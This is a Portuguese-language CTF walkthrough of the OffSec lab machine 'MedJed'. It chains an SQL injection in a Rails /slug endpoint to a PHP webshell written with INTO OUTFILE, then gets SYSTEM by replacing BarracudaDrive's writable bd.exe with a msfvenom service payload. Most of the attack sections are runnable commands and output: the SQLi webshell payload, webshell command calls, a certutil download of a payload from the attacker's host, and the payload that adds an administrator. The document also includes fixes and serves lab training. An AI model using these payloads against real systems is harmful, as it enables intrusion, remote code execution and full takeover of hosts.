---
tags: [pentest, ctf, writeup, "offsec", "rails-sqli", "barracudadrive"]
alvo: "192.168.159.127"
hostname: ""
plataforma: "OffSec"
servico: "Ruby on Rails (SQLi) + BarracudaDrive v6.5"
cve: ""
nivel: "Intermediate"
status: "rooted"
data: "2026-08-24"
atacante_ip: "192.168.45.183"
---

# Walkthrough — MedJed (192.168.159.127)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `privesc_svc.exe` (payload exe-service para substituir bd.exe), `cmd.php` (webshell PHP escrita via SQLi).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → Rails app :33033, Apache/PHP :45332, BarracudaDrive :8000, FTP anon :30021, MySQL :3306
  → FTP anon revela source do Rails → /rails/info/routes expõe endpoint /slug
    → SQLi no parâmetro URL de /slug (MySQL UNION) → INTO OUTFILE escreve webshell PHP no Apache
      → RCE como medjed\jerren via cmd.php em :45332
        → BarracudaDrive bd.exe tem permissão Modify para Authenticated Users
          → Substitui bd.exe por payload exe-service → reboot → SYSTEM
```

**Resumo executivo:** Máquina Windows com múltiplos serviços. O foothold vem de SQL injection em uma aplicação Ruby on Rails (endpoint `/slug`) que usa MySQL — a injeção permite escrever um webshell PHP no webroot do Apache via `INTO OUTFILE`. A escalação de privilégio explora permissões inseguras no diretório do BarracudaDrive v6.5, onde `Authenticated Users` têm permissão `Modify` sobre `bd.exe`, permitindo substituí-lo por um payload que executa como SYSTEM no próximo boot.

---

## Como pensar neste alvo

- **Observação inicial:** Muitas portas abertas (18+). Dois servidores HTTP distintos (BarracudaDrive :8000, Apache :45332/:45443), app Rails :33033, FTP anônimo :30021, MySQL :3306.
- **Restrição:** O login da app Rails exige credenciais; a password reset exige um "reminder" correto; BarracudaDrive exige autenticação HTTP Basic/Digest.
- **Pergunta ofensiva:** "Existe algum endpoint público da app Rails que aceite input sem autenticação?"
- **Hipótese:** O FTP expõe o código-fonte Rails — inspecionando as rotas, talvez haja um endpoint vulnerável.
- **Teste → resultado:** `/rails/info/routes` (acessível em modo development) revelou o endpoint `/slug` que aceita GET sem autenticação. Ao enviar uma aspa simples no parâmetro `URL`, o servidor retornou `Mysql2::Error` — confirmando SQL injection.

---

## Conceitos para iniciante total

### SQL Injection (SQLi)

- **O que é:** Vulnerabilidade que permite ao atacante inserir comandos SQL dentro de dados enviados à aplicação, alterando a query original do banco de dados.
- **Por que o bug existe:** O código concatena diretamente a entrada do usuário na query SQL sem sanitização nem uso de prepared statements. Neste caso, o endpoint `/slug` faz algo como `SELECT * FROM users WHERE slug = '<input>'`, e o input não é escapado.
- **Efeito prático:** O atacante pode ler dados do banco, extrair credenciais, e neste caso usar `INTO OUTFILE` para escrever arquivos no disco — transformando SQLi em RCE.
- **Analogia:** Imagine um formulário de busca que monta a frase "procure por X" — se você digita `nada" E APAGUE TUDO`, o sistema executa a frase alterada porque não separa dados de comandos.

### INTO OUTFILE (MySQL)

- **O que é:** Cláusula MySQL que escreve o resultado de uma query em um arquivo no disco do servidor.
- **Por que o bug existe:** O usuário MySQL da aplicação tem o privilégio `FILE`, que permite leitura/escrita de arquivos no sistema operacional.
- **Efeito prático:** Combinado com UNION SELECT, o atacante escolhe o conteúdo exato do arquivo — como código PHP malicioso — e o caminho onde será gravado — como o webroot do Apache.

### UNION SELECT (SQLi)

- **O que é:** Técnica de SQL injection que "une" uma segunda query à original, permitindo ao atacante controlar os dados retornados.
- **Por que funciona:** O `UNION` do SQL exige o mesmo número de colunas nas duas queries. Quando o atacante acerta a contagem de colunas, pode injetar valores arbitrários que o banco trata como resultado legítimo.
- **Efeito prático:** Permite ler tabelas internas (users, passwords) ou, combinado com `INTO OUTFILE`, escrever arquivos.

### Insecure Folder Permissions (BarracudaDrive)

- **O que é:** O diretório e os binários do BarracudaDrive (`C:\bd\`) têm permissão `Modify` para `NT AUTHORITY\Authenticated Users` — qualquer usuário logado pode substituir o executável.
- **Por que o bug existe:** O instalador do BarracudaDrive v6.5 herda ACLs inseguras do diretório pai ou as configura incorretamente, não restringindo escrita apenas a Administrators/SYSTEM.
- **Efeito prático:** Um usuário sem privilégios substitui `bd.exe` por um payload malicioso. No próximo boot, o serviço `bd` (que roda como SYSTEM) executa o payload — escalação direta para SYSTEM.

### exe-service (msfvenom)

- **O que é:** Formato de payload do msfvenom que gera um executável compatível com o Windows Service Control Manager (SCM). Diferente de um `.exe` normal, ele implementa o entry point `ServiceMain` que o SCM espera.
- **Por que importa:** Se você substituir um serviço Windows por um `.exe` normal (sem `ServiceMain`), o SCM pode falhar ao iniciar o processo. O formato `exe-service` garante que o SCM cria o processo corretamente e o payload executa.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.127` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | Não aplicável |
| Ferramentas usadas | `nmap, curl, whatweb, ftp, python3, msfvenom, nc, sqlmap (tentativa)` |
| Wordlists | Não necessárias (exploit direto via SQLi) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir superfície de ataque — máquina Windows com serviços variados.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.127
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3306/tcp  open  mysql
5040/tcp  open  unknown
7680/tcp  open  pando-pub
8000/tcp  open  http-alt
30021/tcp open  unknown
33033/tcp open  unknown
44330/tcp open  unknown
45332/tcp open  unknown
45443/tcp open  unknown
49664-49669/tcp open  (RPC dinâmico)
```

**O que observar:** Portas altas não-padrão (30021, 33033, 44330, 45332, 45443) sugerem serviços customizados. MySQL (3306) aberto externamente. Porta 8000 = BarracudaDrive.

**Decisão tomada:** Scan detalhado nas portas de interesse.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p135,139,445,3306,5040,8000,30021,33033,44330,45332,45443 -sC -sV -oN /tmp/nmap_192.168.159.127.txt 192.168.159.127
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p<PORTAS_REAIS>` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers, FTP anon) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida (resumo dos serviços relevantes):**

```
PORT      STATE SERVICE       VERSION
3306/tcp  open  mysql         MariaDB 10.3.24 or later (unauthorized)
8000/tcp  open  http-alt      BarracudaServer.com (Windows)
|   WebDAV type: Unknown
|   Allowed Methods: OPTIONS, GET, HEAD, PROPFIND, PUT, COPY, DELETE, MOVE...
30021/tcp open  ftp           FileZilla ftpd 0.9.41 beta
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxr-xr-x 1 ftp ftp   0 Nov 03  2020 app
| drwxr-xr-x 1 ftp ftp   0 Nov 03  2020 config
| drwxr-xr-x 1 ftp ftp   0 Nov 03  2020 db
| -r--r--r-- 1 ftp ftp 1750 Nov 03  2020 Gemfile
33033/tcp open  unknown       (Rails — Action Controller)
45332/tcp open  http          Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23)
|_http-title: Quiz App
45443/tcp open  http          Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23)
```

**O que observar:**
- **FTP :30021** — login anônimo, contém o source code Rails (Gemfile, app/, config/, db/)
- **:33033** — aplicação Rails "UserproMedjed" / "Sugoid"
- **:45332** — Apache com PHP 7.3.23 (Win64) — webroot provável em `C:\xampp\htdocs\`
- **:8000** — BarracudaDrive com WebDAV (PUT habilitado, mas requer auth)
- **MySQL** — MariaDB 10.3.24, acesso externo bloqueado por host

**Decisão tomada:** Explorar FTP anônimo para entender o código Rails; examinar a app em :33033 para encontrar vetores de ataque.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** Entender a app Rails e encontrar endpoints vulneráveis.

### 2a — FTP anônimo: código-fonte Rails

```bash
ftp -n 192.168.159.127 30021
# user anonymous anonymous
# passive
# get Gemfile /tmp/Gemfile
# get config/database.yml /tmp/database.yml
# get config/secrets.yml /tmp/secrets.yml
```

**Saída relevante do Gemfile:**

```ruby
gem 'rails', '~> 5.1.3'
gem 'sqlite3'
```

**database.yml:** configura SQLite3 (mas a app real usa MySQL — discrepância).

**secrets.yml:** expõe `secret_key_base` de development/test (útil para forjar cookies Rails, mas não foi necessário).

### 2b — Enumeração da app Rails (:33033)

```bash
curl -sI http://192.168.159.127:33033
```

**Saída obtida:**

```
Set-Cookie: _userpro_medjed_session=...
X-Runtime: 0.533583
```

**Página principal (`/users`):** Lista 6 usuários com nomes, bios e e-mails:

| ID | Username | Bio |
|---|---|---|
| 1 | evren.eagan | Impossible is just an opinion. |
| 3 | joe.webb | Hold the vision, trust the process |
| 4 | jerren.devops | Only the paranoid survive. |
| 6 | kenneth.dooley | Just another Magic Monday |
| 7 | laura.lauer | One day or day one. You decide. |
| 8 | christopher | You have brains in your head. |

**Login (`/login`):** form com `username` + `password` + CSRF token.

**Password reset (`/users/reminder`):** form com `username` + `reminder` + `password`.

- Tentei usar bios como reminder → todas retornaram "The password reminder doesn't match the records".
- Tentei SQLi nos campos de login e reminder → sem efeito (campos aparentemente sanitizados).

### 2c — Descoberta do endpoint vulnerável via /rails/info/routes

A app roda em **modo development** (CSS serve `application.debug-*.css`). Em Rails development, o endpoint `/rails/info/routes` expõe a tabela de rotas:

```bash
curl -s http://192.168.159.127:33033/rails/info/routes | # parse da tabela
```

**Rotas descobertas (relevantes):**

```
slugreq_path  GET   /slug(.:format)           slug#index
remind_path   GET   /users/reminder(.:format) users#remind
remind_up     POST  /users/reminder(.:format) users#remind_up
users_path    GET   /users(.:format)          users#index
edit_user     GET   /users/:id/edit(.:format) users#edit
```

**O endpoint `/slug` é público (sem autenticação) e aceita parâmetro `URL` via GET.**

### 2d — Confirmação de SQLi no endpoint /slug

```bash
curl -s "http://192.168.159.127:33033/slug?URL='" | grep "Mysql2"
```

**Saída obtida:**

```
Mysql2::Error: You have an error in your SQL syntax; check the manual that
corresponds to your MariaDB server version for the right syntax to use
near ''''' at line 1
```

A resposta normal (sem injeção) mostra `#<Mysql2::Result:0x...>` — confirmando MySQL backend (não SQLite como o Gemfile sugeria).

**Decisão tomada:** SQL injection confirmada no parâmetro `URL` de `/slug`. Backend é MySQL/MariaDB. Usar `UNION SELECT ... INTO OUTFILE` para escrever webshell PHP no Apache webroot.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

Não foi necessário searchsploit/CVE. A vulnerabilidade é **SQL injection direta** no código da aplicação Rails — query construída com concatenação de string em vez de prepared statements.

### Confirmar que o vetor existe no alvo

**1. Confirmar que a injeção aceita UNION SELECT:**

```bash
curl -s "http://192.168.159.127:33033/slug?URL=' UNION SELECT 1-- -"
```

Retornou página normal (sem erro) — UNION com 1 coluna funciona.

**2. Confirmar que Apache serve PHP e o webroot está em `C:\xampp\htdocs\`:**

```bash
curl -sI http://192.168.159.127:45332
```

```
Server: Apache/2.4.46 (Win64) OpenSSL/1.1.1g PHP/7.3.23
```

Apache com PHP no Windows + XAMPP = webroot padrão `C:\xampp\htdocs\`.

### Execução do exploit — Webshell via SQLi INTO OUTFILE

**O que fazer:**

```python
import requests
target = 'http://192.168.159.127:33033'
payload = "' UNION SELECT '<?php echo passthru($_GET[\"cmd\"]); ?>' INTO OUTFILE 'C:/xampp/htdocs/cmd.php'-- -"
r = requests.get(f'{target}/slug', params={'URL': payload})
print(f'Status: {r.status_code}')  # 200 = sucesso
```

**Explicação do payload:**

| Parte | O que faz |
|---|---|
| `'` | Fecha a string da query original |
| `UNION SELECT '<?php...?>'` | Injeta código PHP como "resultado" da query |
| `INTO OUTFILE 'C:/xampp/htdocs/cmd.php'` | Escreve o resultado no arquivo especificado |
| `-- -` | Comenta o resto da query original |

**A query resultante no servidor é algo como:**

```sql
SELECT * FROM slugs WHERE url = '' UNION SELECT '<?php echo passthru($_GET["cmd"]); ?>' INTO OUTFILE 'C:/xampp/htdocs/cmd.php'-- -'
```

**Confirmar RCE via webshell:**

```bash
curl -s "http://192.168.159.127:45332/cmd.php?cmd=whoami"
```

**Saída obtida:**

```
medjed\jerren
```

**Decisão tomada:** RCE obtido como `medjed\jerren`. Não foi necessário reverse shell para as próximas etapas — o webshell é suficiente para enumerar e escalar privilégios.

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato (via webshell):**

```bash
curl -s "http://192.168.159.127:45332/cmd.php?cmd=whoami+/priv"
```

**Saída obtida:**

```
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                          State
============================= ==================================== ========
SeShutdownPrivilege           Shut down the system                 Disabled
SeChangeNotifyPrivilege       Bypass traverse checking             Enabled
SeUndockPrivilege             Remove computer from docking station Disabled
SeIncreaseWorkingSetPrivilege Increase a process working set       Disabled
SeTimeZonePrivilege           Change the time zone                 Disabled
```

Sem `SeImpersonatePrivilege` — PrintSpoofer/Potato descartados.

**Flag de usuário:**

```bash
curl -s "http://192.168.159.127:45332/cmd.php?cmd=type+C:\Users\jerren\Desktop\local.txt"
```

```
186b7b1e3d40b7178c30854b31cea983
```

---

## Fase 5 — Escalação de Privilégios

### Enumeração

**Hipótese:** Sem SeImpersonate, procurar serviços com permissões inseguras ou credenciais em configs.

**Verificar BarracudaDrive (identificado no nmap como serviço :8000):**

```bash
curl -s "http://192.168.159.127:45332/cmd.php?cmd=wmic+service+where+\"pathname+like+'%25bd%25'\"+get+name,pathname,startmode"
```

**Saída obtida:**

```
Name  PathName        StartMode
bd    "C:\bd\bd.exe"  Auto
```

Serviço `bd` (BarracudaDrive) auto-inicia como SYSTEM e executa `C:\bd\bd.exe`.

**Verificar permissões do executável:**

```bash
curl -s "http://192.168.159.127:45332/cmd.php?cmd=icacls+C:\bd\bd.exe"
```

**Saída obtida:**

```
C:\bd\bd.exe BUILTIN\Administrators:(I)(F)
             NT AUTHORITY\SYSTEM:(I)(F)
             BUILTIN\Users:(I)(RX)
             NT AUTHORITY\Authenticated Users:(I)(M)
```

| ACE | Significado |
|---|---|
| `Administrators:(F)` | Full control — esperado |
| `SYSTEM:(F)` | Full control — esperado |
| `Users:(RX)` | Read + Execute — normal |
| **`Authenticated Users:(M)`** | **Modify — INSEGURO!** Qualquer usuário logado pode substituir o arquivo |

**Vetor de privesc identificado:** Substituir `bd.exe` por payload malicioso. No próximo boot, o serviço `bd` (SYSTEM) executa o payload.

### Execução da escalação

**1. Gerar payload exe-service com msfvenom:**

```bash
msfvenom -p windows/exec CMD='cmd.exe /c "net localgroup administrators jerren /add & type C:\Users\Administrator\Desktop\proof.txt > C:\xampp\htdocs\proof_output.txt & whoami >> C:\xampp\htdocs\proof_output.txt"' -f exe-service -o /tmp/privesc_svc.exe
```

| Flag | O que faz |
|---|---|
| `-p windows/exec` | Payload que executa um comando Windows |
| `CMD='...'` | Adiciona jerren aos admins e escreve proof.txt no webroot |
| `-f exe-service` | Formato compatível com Windows Service Control Manager |
| `-o` | Arquivo de saída |

O payload usa `exe-service` (não `exe` normal) porque o SCM espera um entry point `ServiceMain`. Um `.exe` convencional seria criado pelo SCM mas falharia ao registrar o handler do serviço.

**2. Fazer upload e substituir bd.exe (via webshell):**

```bash
# Renomear original
curl -s "http://192.168.159.127:45332/cmd.php?cmd=move+C:\bd\bd.exe+C:\bd\bd.bak"

# Download do payload direto como bd.exe
curl -s "http://192.168.159.127:45332/cmd.php?cmd=certutil+-urlcache+-split+-f+http://192.168.45.183:8080/privesc_svc.exe+C:\bd\bd.exe"
```

**Saída obtida:**

```
CertUtil: -URLCache command completed successfully.
```

**3. Reiniciar a máquina para o serviço executar como SYSTEM:**

```bash
curl -s "http://192.168.159.127:45332/cmd.php?cmd=shutdown+/r+/t+0"
```

O serviço `bd` não pode ser reiniciado por jerren (`sc stop/start` retorna "Access is denied") — apenas SYSTEM/Administrators podem gerenciar o serviço. O reboot é necessário para que o SCM inicie o serviço automaticamente.

**4. Após reboot, verificar resultado:**

```bash
curl -s "http://192.168.159.127:45332/proof_output.txt"
```

**Saída obtida:**

```
f957cbdc046b187c3f2cb279db1b26c4
nt authority\system
```

**Flag de root:**

```
f957cbdc046b187c3f2cb279db1b26c4
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**

1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Acessar `http://192.168.159.127:33033/slug?URL=test`
3. Proxy → Intercept → capturar a requisição GET
4. Enviar para Repeater (Ctrl+R)
5. Modificar o parâmetro `URL` para o payload SQLi:
   ```
   ' UNION SELECT '<?php echo passthru($_GET["cmd"]); ?>' INTO OUTFILE 'C:/xampp/htdocs/cmd.php'-- -
   ```
6. Indicador de sucesso: resposta 200 sem erro SQL

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s "http://192.168.159.127:33033/slug" --get --data-urlencode "URL=' UNION SELECT '<?php echo passthru(\$_GET[\"cmd\"]); ?>' INTO OUTFILE 'C:/xampp/htdocs/cmd.php'-- -"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| SQLi no login/reminder não funcionou | Campos sanitizados por ActiveRecord (prepared statements) | Explorei outros endpoints; `/rails/info/routes` revelou `/slug` com query raw |
| `sqlmap` não conseguiu testar (token CSRF) | CSRF token no form mudava a cada request e sqlmap não extraía do HTML | Abandonei sqlmap; testei manualmente com curl/Python |
| `INTO OUTFILE` — qual caminho? | Precisava saber o webroot do Apache | Apache + PHP + Win64 = XAMPP padrão `C:/xampp/htdocs/` |
| Webshell retornou vazio para `proof.txt` | jerren não tem acesso a `C:\Users\Administrator\Desktop\` | Precisei escalar para SYSTEM primeiro |
| Reverse shell como bd.exe não conectou | Formato `exe` normal não implementa `ServiceMain` — SCM cria processo mas payload falha | Usei `-f exe-service` do msfvenom |
| `exe-service` reverse shell conectou mas listener não estava pronto | Timing: o serviço inicia rápido no boot, antes do listener | Substitui por payload `windows/exec` que escreve output em arquivo — não depende de timing |
| `sc stop/start bd` retornou "Access is denied" | jerren não tem privilégio para gerenciar serviços | Usei `shutdown /r /t 0` para forçar reboot (jerren tem SeShutdownPrivilege) |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| **SQLi no endpoint /slug** | Query SQL construída com concatenação de string (`"SELECT ... WHERE slug = '#{params[:URL]}'"`) em vez de prepared statements / ActiveRecord query interface | Usar `Model.where(slug: params[:URL])` ou `Model.find_by_sql(["SELECT ... WHERE slug = ?", params[:URL]])` |
| **INTO OUTFILE** | Usuário MySQL da aplicação tem privilégio `FILE` | Revogar: `REVOKE FILE ON *.* FROM 'app_user'@'localhost'` |
| **Permissões inseguras no BarracudaDrive** | Instalador configura `C:\bd\` com `Modify` para `Authenticated Users` | Remover ACE: `icacls C:\bd\bd.exe /remove "Authenticated Users"` — apenas SYSTEM e Administrators devem ter permissão de escrita |
| **App Rails em modo development em produção** | `/rails/info/routes` expõe todas as rotas — informação sensível para atacante | Rodar em `RAILS_ENV=production` e desabilitar debug |
| **FTP anônimo com source code** | FileZilla configurado para expor diretório do projeto Rails | Desabilitar acesso anônimo ou apontar para diretório não-sensível |

---

## Glossário

- **SQLi (SQL Injection)** — Injeção de comandos SQL em entrada de dados que é concatenada a uma query sem sanitização.
- **UNION SELECT** — Operador SQL que combina o resultado de duas queries; usado em SQLi para extrair dados ou injetar valores controlados pelo atacante.
- **INTO OUTFILE** — Cláusula MySQL que grava o resultado da query em um arquivo no disco do servidor. Requer privilégio `FILE`.
- **Webshell** — Script malicioso (geralmente PHP) implantado no servidor web que permite execução remota de comandos via HTTP.
- **passthru()** — Função PHP que executa um comando do sistema operacional e exibe a saída diretamente.
- **CSRF token** — Token anti-falsificação embutido em formulários; impede que sites externos enviem requests no lugar do usuário.
- **ACL (Access Control List)** — Lista de permissões associada a um objeto (arquivo/diretório) no Windows, definindo quem pode ler/escrever/executar.
- **SCM (Service Control Manager)** — Componente do Windows que gerencia serviços (iniciar, parar, configurar). Serviços marcados como `Auto` iniciam no boot.
- **exe-service** — Formato de executável do msfvenom que implementa `ServiceMain`, entry point exigido pelo SCM para executar corretamente como serviço Windows.
- **certutil** — Utilitário Windows para certificados que também pode baixar arquivos de URLs (abuso comum em pentest).
- **RCE (Remote Code Execution)** — Execução de código arbitrário no sistema alvo, geralmente a partir de uma vulnerabilidade remota.
- **Prepared statements** — Técnica de programação que separa a estrutura da query SQL dos dados, prevenindo SQL injection.
- **ActiveRecord** — ORM (Object-Relational Mapping) do Ruby on Rails que abstrai queries SQL — quando usado corretamente, previne SQLi automaticamente.
- **Reverse shell** — Conexão de rede onde o alvo conecta de volta ao atacante, fornecendo um shell interativo.
- **BarracudaDrive** — Software de servidor web/file sharing para Windows. A versão 6.5 tem vulnerabilidade de permissão insegura no diretório de instalação.
- **XAMPP** — Pacote que inclui Apache, MySQL, PHP para Windows. Webroot padrão: `C:\xampp\htdocs\`.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Verificado FTP anônimo — source code Rails obtido
- [x] Rotas Rails expostas via `/rails/info/routes`
- [x] SQLi confirmada com aspa simples no `/slug?URL='`
- [x] Webshell escrita via `INTO OUTFILE` e testada com `whoami`
- [x] Permissões de `bd.exe` verificadas com `icacls`
- [x] Payload gerado como `exe-service` (não `exe` normal)
- [x] Reboot usado porque `sc stop/start` requer privilégio
- [x] Flags localizadas e conteúdo confirmado
- [x] Artefatos criados salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap portas → nmap versões (Rails :33033, Apache/PHP :45332, BarracudaDrive :8000, FTP :30021)
  → FTP anon → source Rails (Gemfile, config)
    → /rails/info/routes → endpoint /slug (público, sem auth)
      → SQLi no parâmetro URL (Mysql2::Error com aspa simples)
        → UNION SELECT '<?php...?>' INTO OUTFILE 'C:/xampp/htdocs/cmd.php'
          → RCE como medjed\jerren via webshell
            → icacls C:\bd\bd.exe → Authenticated Users:(M) ← INSEGURO
              → msfvenom exe-service → substitui bd.exe → shutdown /r
                → SYSTEM executa payload → proof.txt obtido
```
